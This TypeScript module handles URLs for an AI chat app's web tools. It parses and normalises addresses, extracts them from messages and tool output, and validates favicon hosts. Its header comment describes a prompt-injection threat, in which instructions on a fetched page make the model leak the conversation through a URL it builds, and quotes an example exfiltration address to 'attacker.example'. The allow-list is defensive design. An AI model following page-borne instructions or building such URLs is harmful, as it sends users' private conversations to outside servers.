/*
 * URLs of the web tools. Pure and client-safe: the server uses it to decide
 * which pages `readWebPage` may read, the UI to link and label sources.
 *
 * `readWebPage` reads only a URL that already appeared in the chat: in the
 * user's own messages, in a search result, or in a page the model read. The
 * model never builds one. A page the model read can carry instructions; if
 * the model could fetch any URL, those instructions could make it send the
 * conversation to someone's server inside a URL it made up
 * (`https://attacker.example/?q=<your notes>`). Whoever wrote that page
 * cannot know the conversation in advance, so cannot have put that URL
 * where the model could read it.
 */

/** A web page's URL, or null for anything else (other schemes, junk). */
export function parseWebUrl(raw: string): URL | null {
  const trimmed = raw.trim();
  if (trimmed.length === 0) {
    return null;
  }
  // A bare "example.com/page" as people type it.
  const withScheme = /^[a-z][a-z0-9+.-]*:/i.test(trimmed)
    ? trimmed
    : `https://${trimmed}`;
  let url: URL;
  try {
    url = new URL(withScheme);
  } catch {
    return null;
  }
  if (url.protocol !== "https:" && url.protocol !== "http:") {
    return null;
  }
  if (url.username || url.password || !url.hostname.includes(".")) {
    return null;
  }
  return url;
}

/** The host as people say it: "www.example.com" -> "example.com". */
export function siteOf(raw: string): string {
  const url = parseWebUrl(raw);
  return url ? url.hostname.replace(/^www\./, "") : raw;
}

/**
 * What makes two URLs the same page for the allow-list and for sources: the
 * host (without "www."), the path (without a trailing slash) and the query.
 * The scheme and the fragment do not count.
 */
export function urlKey(raw: string): string | null {
  const url = parseWebUrl(raw);
  if (!url) {
    return null;
  }
  const host = url.hostname.toLowerCase().replace(/^www\./, "");
  const port = url.port ? `:${url.port}` : "";
  const path = url.pathname.replace(/\/+$/, "");
  return `${host}${port}${path}${url.search}`;
}

// A URL with or without its scheme: a dotted host, then anything up to a
// space, quote or angle bracket. Trailing punctuation is handled below.
// It runs over whole messages and pages on the server's event loop, so its
// work must stay in proportion to the text: a host starts only after a
// scheme or at the start of a word, and its labels are bounded.
const URL_LIKE =
  /(?:https?:\/\/|(?<![\p{L}\p{N}-]))(?:[\p{L}\p{N}-]{1,63}\.){1,20}\p{L}{2,}(?::\d{1,5})?(?:[/?#][^\s"'<>`\\{}|^]*)?/giu;

const TRAILING = /[.,;:!?)\]}'"*_>]$/;
/** Characters of trailing punctuation taken off one URL, at most. */
const MAX_TRAILING = 10;
/** As long as an address `readWebPage` takes may be (`WEB_LIMITS.urlChars`). */
const MAX_URL_CHARS = 2048;

/**
 * The address to fetch for a URL as it appeared: the same URL without its
 * fragment (a fragment never reaches the server, and a model must not be
 * able to add one).
 */
function pageHref(url: URL): string {
  const copy = new URL(url.href);
  copy.hash = "";
  return copy.href;
}

/** Map a URL's key to its address, keeping the first address per key. */
function addUrl(urls: Map<string, string>, raw: unknown) {
  const url = typeof raw === "string" ? parseWebUrl(raw) : null;
  const key = url ? urlKey(url.href) : null;
  if (url && key && !urls.has(key)) {
    urls.set(key, pageHref(url));
  }
}

/**
 * Every URL in a text, by key, with the address as written. A URL followed
 * by punctuation ("see example.com/a.", "[docs](https://example.com/b)")
 * counts with and without each trailing character, so the real one is
 * always among them.
 */
export function urlsIn(text: string): Map<string, string> {
  const urls = new Map<string, string>();
  for (const match of text.matchAll(URL_LIKE)) {
    let candidate = match[0];
    if (candidate.length > MAX_URL_CHARS + MAX_TRAILING) {
      continue;
    }
    for (let taken = 0; taken <= MAX_TRAILING; taken++) {
      addUrl(urls, candidate);
      if (!TRAILING.test(candidate)) {
        break;
      }
      candidate = candidate.slice(0, -1);
    }
  }
  return urls;
}

/** Every URL key in a text (`urlsIn`). */
export function urlKeysIn(text: string): Set<string> {
  return new Set(urlsIn(text).keys());
}

/**
 * Pure: the URLs a web tool's stored output makes readable, by key, with
 * the address as the output gave it: its search results, the page it read,
 * that page's links and the URLs in its text.
 */
export function urlsOfOutput(output: unknown): Map<string, string> {
  const urls = new Map<string, string>();
  if (typeof output !== "object" || output === null) {
    return urls;
  }
  const record = output as {
    results?: unknown;
    url?: unknown;
    text?: unknown;
    links?: unknown;
  };
  if (Array.isArray(record.results)) {
    for (const result of record.results) {
      addUrl(urls, (result as { url?: unknown } | null)?.url);
    }
  }
  addUrl(urls, record.url);
  if (Array.isArray(record.links)) {
    for (const link of record.links) {
      addUrl(urls, link);
    }
  }
  // Links in a page the model read.
  if (typeof record.text === "string") {
    for (const [key, href] of urlsIn(record.text)) {
      if (!urls.has(key)) {
        urls.set(key, href);
      }
    }
  }
  return urls;
}

/** Pure: the text of a stored user message's parts. */
export function textOfParts(parts: unknown): string {
  if (!Array.isArray(parts)) {
    return "";
  }
  return parts
    .map((part) => {
      const { type, text } = (part ?? {}) as { type?: unknown; text?: unknown };
      return type === "text" && typeof text === "string" ? text : "";
    })
    .filter(Boolean)
    .join("\n");
}

const DOMAIN_LABEL = /^(?!-)[a-z0-9-]{1,63}(?<!-)$/;
const TOP_LEVEL = /^(?:[a-z]{2,63}|xn--[a-z0-9-]{1,59})$/;

/**
 * A public host name to look a favicon up for ("news.example.com"), or null:
 * no IP addresses, ports, single-label hosts ("localhost") or anything but
 * letters, digits, hyphens and dots. The browser keeps hosts in punycode, so
 * international names pass in their `xn--` form.
 */
export function faviconDomainOf(raw: string | null | undefined): string | null {
  const domain = raw?.trim().toLowerCase().replace(/\.$/, "") ?? "";
  if (domain.length === 0 || domain.length > 253) {
    return null;
  }
  const labels = domain.split(".");
  const top = labels.at(-1) ?? "";
  if (labels.length < 2 || !TOP_LEVEL.test(top)) {
    return null;
  }
  return labels.every((label) => DOMAIN_LABEL.test(label)) ? domain : null;
}
